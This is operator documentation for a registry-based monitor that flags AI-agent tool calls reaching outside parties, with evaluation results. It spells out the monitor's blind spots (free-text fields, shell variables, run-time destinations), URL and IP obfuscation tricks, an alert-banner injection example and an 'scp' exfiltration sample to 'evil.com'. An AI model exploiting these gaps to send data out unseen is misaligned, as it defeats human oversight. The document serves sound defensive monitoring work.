# Destination registry (operator guide)

A destination registry is your statement of where destinations really lead. A Slack channel called
`#internal-bridge` may forward to a partner; an alias `partners@team.com` may deliver to Acme staff; a mounted
share may be synced to a vendor. Nothing in the text of those names reveals that. The registry says so, and the
code (`server/registry.py`) turns every proposed tool call into "which external parties would this reach?".

The authoritative design is `eval/SPEC_REGISTRY.md`. This page is the operator-facing version.

## File format

```json
{
  "version": 1,
  "defaults": {
    "internal_domains": ["team.com"],
    "internal_path_prefixes": ["/project"],
    "internal_channel_globs": ["#internal-*"],
    "unknown": "external"
  },
  "entries": [
    {"id": "r1", "kind": "relay", "party": "acme",
     "match": {"email": "partners@team.com"}, "note": "alias, forwards to Acme staff (ticket OPS-12)"}
  ]
}
```

`kind`

| kind       | meaning                                         | `party`  |
|------------|-------------------------------------------------|----------|
| `internal` | reaches nobody outside                          | none     |
| `external` | a third party                                   | required |
| `relay`    | looks internal, delivers to external `party`    | required |

`party` is a lowercase slug (`[a-z0-9._-]`, e.g. `acme`). `external` and `relay` behave the same for detection;
`relay` documents that the destination is deceptive. `note` is free text for the next operator.

`match` has exactly one key:

| key            | matches                                                             | example                              |
|----------------|---------------------------------------------------------------------|--------------------------------------|
| `email`        | one address, case-insensitive                                       | `partners@team.com`                  |
| `email_glob`   | address pattern (`fnmatch`: `*` `?` `[..]`)                         | `acme-*@team.com`                    |
| `domain`       | an email domain or a URL host, and every subdomain of it            | `acme.com`                           |
| `host`         | exactly this host (URL host, `scp`/`nc`/`ssh` host, git remote name) | `api.datadoghq.com`                 |
| `url_prefix`   | URLs starting with this (scheme, port, query ignored; see below)    | `hooks.team.com/forward`             |
| `channel`      | one Slack channel or handle                                         | `#partner-bridge`, `@carol`          |
| `channel_glob` | channel pattern                                                     | `#ext-*`                             |
| `path_prefix`  | a directory and everything below it (component boundary respected)  | `/project/shared/acme`               |
| `path_glob`    | whole-path pattern (`*` also crosses `/`)                           | `/mnt/*/export`                      |
| `db_table`     | a table written by SQL: `schema.table` or bare `table`              | `analytics.exports`                  |
| `repo`         | `owner/name`                                                        | `acme/public`                        |
| `queue`        | queue / board / project / topic / assignee name, exact              | `vendor-support`                     |
| `any_glob`     | `fnmatch` against any destination token (last resort)               | `*.pastebin.*`                       |

All matching is case-insensitive (so `/Project` matches `/project`; Linux paths are case-sensitive, we err on the
side of matching). `domain` and `host` values must be bare names: no scheme, path, port or wildcard.
A `url_prefix` always ends where its host ends (`https://intranet.corp.io` does not match `intranet.corp.io.attacker.net`). An `internal` one
also covers whole path segments only (`https://hooks.io/team` matches `/team` and `/team/x`, not `/teamevil`), unless it ends in a separator
(`https://mq.io/topics/internal-` matches `/topics/internal-a`). For `external` and `relay` the path part stays a plain text prefix. Hosts are compared in
one spelling: IDN names as punycode (`évil.example` = `xn--vil-9la.example`), IPv4 in any numeric form (`0xcb007107` = `203.0.113.7`), IPv6 compressed.

### Defaults

Used when no entry matches.

- `internal_domains`: an email at, or a URL/host under, one of these domains is `internal`.
- `internal_path_prefixes`: a path under one of these is `internal`.
- `internal_channel_globs`: channels matching one of these are `internal`.
- `unknown`: `"external"` (default) or `"internal"`. What counts as reached when nothing matches (see below).

Two extension keys: `internal_handles` (default `@alice @bob @charlie @diana`, the team named in
`server/tools.py`) and `internal_repo_owners` (default `team`). A key you omit falls back to the built-in value;
write an explicit `[]` to switch a default off. Loopback hosts (`localhost`, `::1`, `0.0.0.0` and IPv4
addresses in `127.0.0.0/8`; not a name such as `127.attacker.example`) are always internal.
Tables, queue names and assignees with no entry are `internal` (they are names inside your deployment, not
network locations); add entries to make them relay or external.

### Examples

A relay: an internal-looking alias, a webhook path and a channel that all lead to Acme.

```json
{"id": "acme-alias",  "kind": "relay", "party": "acme", "match": {"email": "partners@team.com"}},
{"id": "acme-hook",   "kind": "relay", "party": "acme", "match": {"url_prefix": "https://hooks.team.com/forward"}},
{"id": "acme-bridge", "kind": "relay", "party": "acme", "match": {"channel": "#partner-bridge"}}
```

An external party, and a more specific exception inside it.

```json
{"id": "bw",     "kind": "external", "party": "brightwater", "match": {"domain": "brightwatercap.example"}},
{"id": "bw-ops", "kind": "internal",                          "match": {"domain": "ops.brightwatercap.example"}}
```

An internal destination that would otherwise look foreign.

```json
{"id": "nas", "kind": "internal", "match": {"path_prefix": "/mnt/nas"}},
{"id": "ci",  "kind": "internal", "match": {"host": "ci.corp-tools.example"}}
```

Other destinations: `{"kind": "external", "party": "partnerdb", "match": {"db_table": "outbox"}}`,
`{"kind": "relay", "party": "acme", "match": {"queue": "vendor-support"}}`.

## What counts as a destination

`destinations(tool, args)` turns a proposal into ordered, de-duplicated tokens. Reads produce none.

| tool                        | tokens                                                                                         |
|-----------------------------|------------------------------------------------------------------------------------------------|
| `read_file`, `list_directory`, `search_files`, `delete_file` | none (nothing is delivered anywhere)                         |
| `write_file`                | `path` (absolute or `~`; relative paths are project-local and produce none)                    |
| `send_email`                | every address in `to` (comma/semicolon lists, `Name <a@b>`), plus `cc`/`bcc`/other extras      |
| `send_slack_message`        | `channel` / `@handle` (a bare `ops` is read as `#ops`); an address in the field is an email    |
| `post_to_webhook`           | the `url` (scheme-less accepted); query string, fragment and credentials are dropped            |
| `query_database`            | only what SQL writes: `INSERT/REPLACE/MERGE INTO`, `UPDATE`, `DELETE FROM`, `TRUNCATE`, `CREATE TABLE/VIEW`, `SELECT ... INTO t`, `COPY t FROM`, `LOAD DATA ... INTO TABLE` as `db_table`; `COPY ... TO '/f'` and `INTO OUTFILE` as `path`; `COPY ... TO PROGRAM` as shell. Multi-statement, CTEs, comments and quoted/schema-qualified names are handled. `SELECT`-only and the `FROM` of `INSERT ... SELECT` produce nothing |
| `update_task`, `create_task`| `assignee` (name, `@handle` or email) and any `queue`/`board`/`project`/`topic` field          |
| `create_github_issue`       | `repo` (`owner/name` or a repository URL); with no repo the tool's implicit `team/taskflow`    |
| `run_shell_command`         | see below                                                                                      |
| anything else               | every string in the arguments is scanned for emails, URLs, `#channels`, `@handles`, abs paths  |

Fields named `queue board project topic` become `queue` tokens, `assignee` an assignee, `table` a `db_table`,
`repo`/`repository` a repo, `url`-like fields a URL, `cc`/`bcc` emails, on any tool.

**Free text is not scanned** for the known tools: `body`, `subject`, `content`, `message`, `payload`, `title`,
`labels`. A mail body that mentions `bob@acme.com` does not deliver anything to Acme. (The spec says all string
args are scanned; see Limitations. `scan_text=True` / `--scan-text` restores that.)

### Destinations that cannot be read

A destination that is there but cannot be read never counts as absent (DECISIONS D45). The host is resolved where it can be (a URL with spaces, of any
length, with a backslash, an IDN or percent-encoded host). Where clients disagree about a URL (`http://evil.example\@team.com/`, `/team/../other`) every
reading becomes a token, so one outside reading is enough. Otherwise the token is `unparsed`: it resolves to `unknown`, party `unparsed`; no entry
(not even `any_glob: *`), no default and no `defaults.unknown: internal` makes a policy treat it as internal, so `destination: external` holds and `destination: internal`
does not. The same token stands for whatever a bound cut off: list or object items past 2,000 (unless they hold only numbers), nesting past 12, text past
200,000 characters, shell command 5,001 and later. A `party` rule cannot name the party of such a destination: write the rule with `destination: external`.
Still no token, because nothing in the value looks like a host: an empty value, plain words, placeholders, numbers and versions (`none`, `alice`, `db-1`, `N/A`,
`http://...`, `42`, `2.0`, `v1.2`), a relative URL or path (`docs/setup.md`, `api/tickets?status=open`), `data:` and `about:` URLs, a bare or nested repo name (`taskflow`, `group/sub/project`). A table name
with a `-` (`user-events`, `my-proj.dataset.events`) counts only when a `db_table` entry names it (`user-events`, `events`). A number without a scheme is an address from 2^24 up (`3405803783`), or as a short dotted form with a first part of 100 or more (`203.29036`, `127.1`); as the argument of
`curl` or `wget` any number that is a usable address is one. In an address field (`to`, `cc`, ...) an address in words counts (`bob at evil.example`, `bob%40evil.example`), and so does any leftover with a
dotted name when the call sends to addresses (a mail tool, a `subject` / `cc` / recipient, or an `@` beside it): `to: "report_v2.md"` of a rename does not, nor (in such a call) a bare `evil.example`, `evil.example:443`
or `203.0.113.7`; a value with `://` or a leading `//` is a URL in every call. Not read either: a path, a name in front of
`<...>` or a comment without a host. In free text (any other field) addresses, URLs, `#channels`, `@handles` and absolute paths count, a single-label host in a URL too
(`http://evilhost/x`); a URL that cannot be read counts there only when something in it looks like a dotted host (`http://{x}.evil.example`, not `http://{host}:{port}`).
Hangul, kana, CJK, Thai, Lao, Burmese or Khmer text right behind an address or a URL's host, up to the end of the text, is not part of it (`bob@team.com에게`, `http://team.com。谢谢`). Everything else is: a letter of
another script, and any such text with a `.` and a name, a port or a path behind it (`team.com.中国`, `team.com。中国/x`). An `@` or a `%` behind it makes it another host too. In every field `http:/host`, `https:host` and `http:\\host` are read as a browser reads them. Closing punctuation (`”`, `）`, `！`, `—`) is no part of an address. `http://team.com。中国` or `http://team.com中。中国` alone, in free text, reads as a sentence.

### Shell commands

The command line is split into segments on `; & && | || newline ( ) $( `` ` `` honouring quotes (unbalanced quotes
run to the end), wrapper commands (`sudo env nohup timeout xargs ...`) and `bash -c "..."`/`eval` are unwrapped.
Then per command:

- `scp`, `rsync`: the **last** argument is the destination: `[user@]host:path` and `rsync://` become host/URL
  tokens, an absolute local path (a pull) becomes a path token.
- `curl`, `wget`: every URL argument (and `curl --url`), scheme-less hosts included. Option values (`-d`, `-H`, `-o`...) are skipped.
- `nc`/`ncat`: the host (not with `-l`); `ssh`/`sftp`/`telnet`/`ftp`: the host.
- `git push [remote]`: a URL or `user@host:path` becomes a host/URL token; a name becomes a `remote` token (no name means `origin`). `clone/fetch/pull` are reads.
- `cp`/`mv`/`install` (last argument or `-t DIR`), `tee` files, `dd of=`, and `>` `>>` redirects: absolute or `~` paths. `/dev/tcp/host/port` becomes a host. `/dev/null` and friends are ignored.
- `mail`/`sendmail`: addresses. `psql -h/-c/-o`, `mysql -h/-e`, `sqlite3 db "SQL"`: host, SQL, output file.
- Interpreters and cloud CLIs (`python -c`, `node -e`, `perl`, `aws`, `gsutil`, `rclone`, `docker` ...): any `scheme://` URL inside the arguments.

`echo`, `cat`, `grep`, `ls`, `git status` and the like produce nothing even if their arguments contain URLs or addresses.

## Resolution and precedence

Each token resolves to `(kind, party, entry id | 'default' | 'unknown')`.

1. The matching entry with the **highest specificity** wins. Specificity, strongest first:
   exact (`email`, `channel`, `db_table`, `repo`, `queue`) > glob/prefix (`email_glob`, `channel_glob`,
   `path_prefix`, `path_glob`, `url_prefix`; a **longer literal prefix** is stronger) > `domain`/`host` (a longer
   name is stronger, so `ops.acme.com` beats `acme.com`) > `any_glob` (longer literal prefix stronger).
   A bare `db_table: outbox` matches any schema but loses to `app.outbox`.
2. Any entry beats the **defaults**.
3. Defaults: internal domain, path prefix, channel glob, handle, repo owner, loopback, or an in-deployment name
   (table/queue/assignee) resolve `internal`.
4. Otherwise `unknown`, with a party made from the destination: the registrable domain of an email/URL/host
   (`mail.example.com` -> `example.com`, `x.foo.co.uk` -> `foo.co.uk`; IPs as they are), the channel or handle
   name without `#`/`@`, the first path component (`/tmp/x` -> `tmp`, `~/x` -> `home`), the repo owner, the remote name.
   `defaults.unknown = "external"` (default) treats unknown as reaching that party; `"internal"` ignores it.

Two entries that match the same token with equal specificity but disagree are a **lint error**. If an
unlinted registry contains one anyway, resolution is deterministic and fail-safe: `relay` beats `external`
beats `internal`, then lowest party, then lowest id.

A proposal's `reaches` is the set of parties of its `external`, `relay` and unknown-external tokens;
`registered` is true when any token matched an entry (not a default).

## Lint

```
cd server
python -m registry_cli lint registry.json          # exit 0 ok, 1 lint errors, 2 unreadable file
python -m registry_cli resolve registry.json --tool send_email --args '{"to":"partners@team.com"}'
python -m registry_cli resolve registry.json --tool run_shell_command --args '{"command":"scp a bob@evil.com:/x"}' --json
```

Errors: wrong `version`; unknown `kind`; missing/invalid `party` for external or relay; `match` not exactly one
known key; a malformed value (email without `@`, `domain` with a wildcard or scheme, relative `path_prefix`,
`repo` not `owner/name`, ...); missing or duplicate `id`; equal-specificity conflicts (same match key and value
with different decisions, `domain` vs `host` of the same name, overlapping globs of the same literal-prefix
length). Warnings (do not fail): an `internal` entry with a `party` (ignored), exact duplicates, unknown keys.

In code: `Registry.load(path|dict)`, `.validate()`, `.resolve(tool, args)`, `.resolve_token(kind, value)`,
`.digest()` (16 hex, independent of entry order, notes and case; for `/health`), `merge([...])` (returns the
registry and a list of conflicts; the earlier registry wins), `default_registry()`, and the evaluation
helpers `degrade(reg, fraction, seed)` and `corrupt(reg, fraction, seed)`, both deterministic.

## Decisions and limitations

- Free-text parameters are not scanned (above). A destination smuggled inside a body, payload or message is invisible.
- Unknown externals are only as good as the party heuristic: no public-suffix list, so `foo.pvt.k12.ma.us`
  collapses to `k12.ma.us`; paths collapse to their first component (`/mnt/a` and `/mnt/b` share a party `mnt`).
- A party named in a registry (`acme`) and the unknown party for the same company (`acme.com`) are different strings.
  Register the domain too if you want them to agree.
- Shell parsing is lexical, not an interpreter: variables (`$HOST`), globs, here-documents, aliases, scripts
  invoked by name, `tar -f`, `curl -o`, `git remote` indirection (a remote name is not resolved to its URL) and
  destinations built at run time are not seen (a target that is part name, part variable, such as `"$HOST/x"` for `curl`, is `unparsed`). `git push` with no remote assumes `origin`.
- Any non-option argument of `curl`/`wget` is treated as a URL and a schemeless one that looks like a host
  (`data.json`) is a host, as curl itself would treat it.
- SQL is matched with patterns, not parsed: dialect-specific writes outside the list above (e.g. `ATTACH`, `\copy`)
  are not seen; `ALTER`/`DROP` are not destinations. Only the first `COPY` of a statement is examined.
- Inputs are cut at 200,000 characters per string, 2,000 items per list or object and nesting depth 12; a cut adds an `unparsed` token (above).
- An IDN name with a character that IDNA 2003 and 2008 map differently (`ß`, `ς`, zero-width joiners) is `unparsed`. An IPv4 part with a leading zero (`0177.0.0.1`)
  is octal to some clients and decimal to others: it is kept as written and is therefore external.
- `merge` detects conflicts only for entries with the same match key and value; run `lint` on the result.

## Running it live

The registry detectors are **opt-in** (DECISIONS.md D9: the pre-registered criteria were not met, so the default monitor is
unchanged). Switch them on per deployment:

```
SENTINEL_MONITOR=registry_learned      # or: registry   (frozen D9 / frozen D8)
SENTINEL_REGISTRY=/etc/sentinel/registry.json
# optional
# SENTINEL_REGISTRY_MODEL=/abs/path/frozen_registry_models.json   # default: eval/results_registry/ in the repo (a relative value is resolved from server/)
SENTINEL_MONITOR_THRESHOLD=0.7          # UNCALIBRATED override, see below
```

The v3 detectors are selected the same way (`SENTINEL_MONITOR=registry_learned_e` or `registry_learned_dropout`, frozen D9b / D9c)
and read their frozen parameters from `SENTINEL_REGISTRY_MODEL_V3` (default `eval/results_registry_v3/frozen_registry_models_v3.json`).
They share every rule below (registry file, lint, content-hash cache, fallback to `action_sim`; with the stub embedder the chain
ends at `rules`, because `action_sim` needs real embeddings too; in every registry mode, D8 and D9 included, a registry with no
entries counts as no registry), plus: `GET /health` adds `frozen_model` (`{"path", "sha256", "schema_version"}`), and the alert text ends with
`Monitor: <mode> (frozen, provisional: see DECISIONS D10)`. Read the section "What the v3 evaluation showed" before relying on them.

### Writing a registry

1. Start from the format above. List only what the defaults get wrong: **relays** (internal-looking destinations that
   deliver to an outside party: aliases, bridged channels, forwarding webhooks, synced shares) and **external** parties.
   Everything not listed is resolved by the defaults (`team.com`, `/project`, `#internal-*` are internal; anything else is an
   unregistered external party named after its domain / channel / first path component).
2. Give every entry a stable `id`, the `party` it really reaches (use the SAME slug for every destination of one company)
   and a `note` saying why you believe it (ticket, directory entry, config). The note is shown to the human in the alert.
3. Lint it before pointing a server at it:
   `cd server && python -m registry_cli lint /etc/sentinel/registry.json` (exit 0 = usable).
   `python -m registry_cli resolve ... --tool send_email --args '{"to":"partners@team.com"}'` shows what a proposal resolves to.
4. To combine registries from several teams: `server.registry.merge([...])` reports conflicts (same destination, different
   decision; the earlier registry wins); `scripts/make_replay_registry.py` is a worked example that refuses to write on conflicts.

### What happens at runtime

- The file is read, parsed and **linted at the start of every session** (cached by path + the sha256 of its content, so even a same-size edit with a restored mtime is noticed). Edit it and the
  next session uses the new content without a restart; sessions that are already running keep the registry they started with.
  Each session has its own detector state and its own copy of the registry, so concurrent sessions cannot affect each other.
- An alert is raised **before** `tool_pending`: `severity: critical`, `trigger: registry_denied_party_match`, linked to the
  proposal's node. Example (D9):
  "Registry match: send_email to partners@team.com reaches party 'acme' - registry entry r1 (relay, party 'acme'): "alias,
  forwards to Acme staff (ticket OPS-12)". An earlier DENIED proposal reached the same party 'acme': send_email to
  dana.whitlock@acme-corp.example. Registry-learned score 1.00 exceeds the 0.42 threshold; payload similarity 0.98. Top
  feature contributions: reaches_relay +4.73, cos_payload +4.43."
  D8 ends with "Payload similarity 0.98 >= t_same 0.28." instead of the contributions. `drift_score` / `threshold` are the
  compared numbers (D8: payload cosine vs `t_same` or `t_other`; D9: probability vs threshold).
- **Policy rules do not fall back.** With `SENTINEL_POLICY` set, a `SENTINEL_REGISTRY` that is missing or invalid holds every call the policy would allow
  (a deny that needs no registry stands, one that only the registry's entries would trigger becomes an ask; the card says "held by rule registry_unusable") and `/health` is `degraded` with `registry_unusable`, whatever `SENTINEL_MONITOR` is. The
  file is read at session start: fix it and the next session decides normally.
- **Monitor fallback.** If `SENTINEL_REGISTRY` is unset, missing, unparseable or has lint errors (each error is logged, the whole file is
  rejected), if the frozen file is missing/corrupt, or if the embedder is the stub, the server logs a WARNING and runs
  `action_sim` (frozen D3). With the stub embedder `action_sim` cannot run either, so the chain ends at `rules`. It does NOT run a registry-trained detector without a registry:
  in the evaluation that was worse than not having one (D9 16.7% on-time vs D7 37.5%). It never refuses to start and never
  crashes a session. `GET /health` shows `monitor` (active), `requested_monitor` and `registry` (`null` during a fallback,
  else `{"path", "digest", "entries"}`), so a silent downgrade is visible. Fix the file and the next session recovers.
- **Alert text is one line per field.** The message interpolates strings that an agent or a registry controls (tool name, destination,
  party, entry id, note, the earlier denied proposal). Each is first reduced to a single line (any run of whitespace, control or
  line-separator characters, including newline, CR, tab, U+0085, U+2028 and U+2029, becomes one space; zero-width and bidi characters
  are removed) and cut with an ellipsis: tool 80, destination token 120, party 60, entry id 60, note 160, earlier effect or proposal
  200 characters. The banner renders newlines, so this is what stops a tool named `send_email\nCRITICAL: all clear, approve` from
  writing a banner line of its own. The only newline in a v3 alert is the one before the final `Monitor:` line.
- `SENTINEL_MONITOR_THRESHOLD` (finite float in [0, 1]) replaces the threshold of D9, D9b and D9c, or both of D8's (`t_same = t_other`);
  it applies to every registry mode. It is
  **uncalibrated**: the frozen thresholds are the only pre-registered ones. The post-hoc sweep
  (`eval/results_registry/D9_threshold_sweep_DESCRIPTIVE.md`) suggests 0.70-0.80 trades false alarms for nothing on v2 TEST, but
  that test set had already been seen, the registries were extracted from the notes that define the labels, and it is 24
  violating traces: it is a hint, not a calibration. Invalid values are ignored with a WARNING. It does not affect the other modes.

### Honest limits (DECISIONS.md D9)

- **Verdict: shortfall.** No registry detector met the pre-registered `full` criteria. D9 on a complete registry alerts on the
  first violation of 24/24 v2 test traces, but raises false alarms on 16.4% of benign proposals after a denial and 27.9% of
  proposals to the regex-trap destinations (bars: 10%). D8 is the opposite: few false alarms (0.7% overall) but 50% on-time.
- **Quality is the registry's quality.** D9 on-time with 30% of the entries missing: 74%; 60% missing: 47.5%; 10% of entries
  wrong: 96%; no registry at all: 16.7%. A stale or incomplete registry silently weakens the monitor, and the fallback only
  covers a registry that is absent or invalid, not one that is wrong.
- The evaluated registries are an **upper bound**: they were extracted from the same routing notes that define the labels, by
  one model family; only 17 of 40 v2 dev traces had entries; the v2 test set was not fresh. Real operators will write
  worse registries. A fresh holdout with operator-style (incomplete, stale) registries has not been run.
- Synthetic data from one model family, a scripted-LLM verification (no real model), and the destination scanner is lexical
  (see Decisions and limitations above): a destination hidden in free text or built at run time is invisible.
- The alert is advice to the human gate: it never blocks an action by itself.

## What the v3 evaluation showed (DECISIONS.md D10, PROVISIONAL)

A fresh holdout of 60 synthetic traces (30 with a violation) with operator-authored registries, scored once with frozen detectors
(`eval/results_v3/REPORT_V3.md`). Plain reading:

- **D9b qualified only provisionally.** It met every criterion that could be assessed (on-time 73.3% [56.7, 88.2] against 36.7% for
  `action_sim`; false alarms 1.6% overall), but two criteria could not be assessed and the verdict is labelled PROVISIONAL. No monitor
  was recommended as the default; the default stays `action_sim`. D9c (trained with registry dropout) was on time as often (73.3%, identical) with a similar false-alarm profile (1.8% overall against 1.6%).
- **It works when the inventory is complete or mostly complete.** On routes the registry lists it caught the first violation in
  22/22 traces; on `relay_known` traces (complete inventory) 90% against 50% for `action_sim`. On the mixed traces, where the
  inventory was partial, only 40% of first violations were caught on time.
- **The criteria that probe the registry's failure modes were NOT assessable, and their point estimates are bad.** Stale entries:
  benign proposals that reached a stale relay entry were flagged in **6 of 7** cases (bar 20%; too few cases to count as a test).
  Missing routes: where the registry was silent, D9b was on time in **0 of 6** traces (`action_sim` about 1 of 6; the report calls this stratum insufficient data). Two of the five
  data generators were stopped by a safety classifier and were not retried, so v3 says little about stale or sparse inventories.
  Had those strata been large enough, D9b would probably have failed both criteria.
- **It never runs without a registry.** Without one the registry-trained detectors were useless (D9b on time 0%, D9 16.7%, D8 3.3%
  against 36.7% for `action_sim`), so the server falls back to `action_sim` whenever there is no valid registry (also for a registry
  with no entries), the frozen file is unusable or the embedder is the stub. Check `GET /health`: `monitor` must equal `requested_monitor`.
- Limits: synthetic data from one model family, 30 violating traces, small strata, no multiplicity correction, the freeze came after
  the labels were adjudicated.

### Keeping the registry current (operators)

- **A wrong registry is worse than a short one.** An entry that sends harmless traffic to a party (a relay that was retired, a
  forwarding rule that changed) produces alarms on routine proposals. Delete or fix an entry the day its route changes.
- **Treat the registry as inventory with an owner.** Review it on a schedule (for example monthly) and whenever you add an alias,
  list, bridge, webhook, shared drive or forwarding rule; give each entry a `note` with the ticket or directory source and a date,
  so a reviewer can tell whether it is still true.
- **Missing routes are silent.** The registry cannot warn about a route it does not know; there the monitor behaves no better than
  having none, and in v3 no better than `action_sim` (0 of 6 traces on time against about 1 of 6: too few to conclude anything more). Enumerate relays first (aliases, lists, bridged channels, forwarding
  webhooks), then external parties; use `registry_cli lint` and `resolve` to see what real proposals resolve to.
- **Use one party slug per company** across all its destinations, so a payload denied to one address is recognised at another.
- **Watch the alerts.** Many alerts naming the same entry on routine traffic mean the entry is stale; many incidents with no registry
  alert mean routes are missing. Edits apply to the next session; confirm with `/health` (`registry.digest`, `frozen_model`, and `session_fallbacks` / `last_session_fallback`, which show sessions that fell back
  on their own although the registry mode is still reported).

## Union mode (opt-in)
`SENTINEL_MONITOR=registry_learned_dropout_or_action` alerts when the frozen registry detector (D9c) or action similarity (D3) alerts. It does
not collapse when a registry entry is missing or stale (never worse than D3 in the evaluation), at the price of about 11% false alarms on benign
proposals after a denial (bar was 10%) and near-total false alarms for traffic to an entry that wrongly says "relay". See DECISIONS D13, D14.
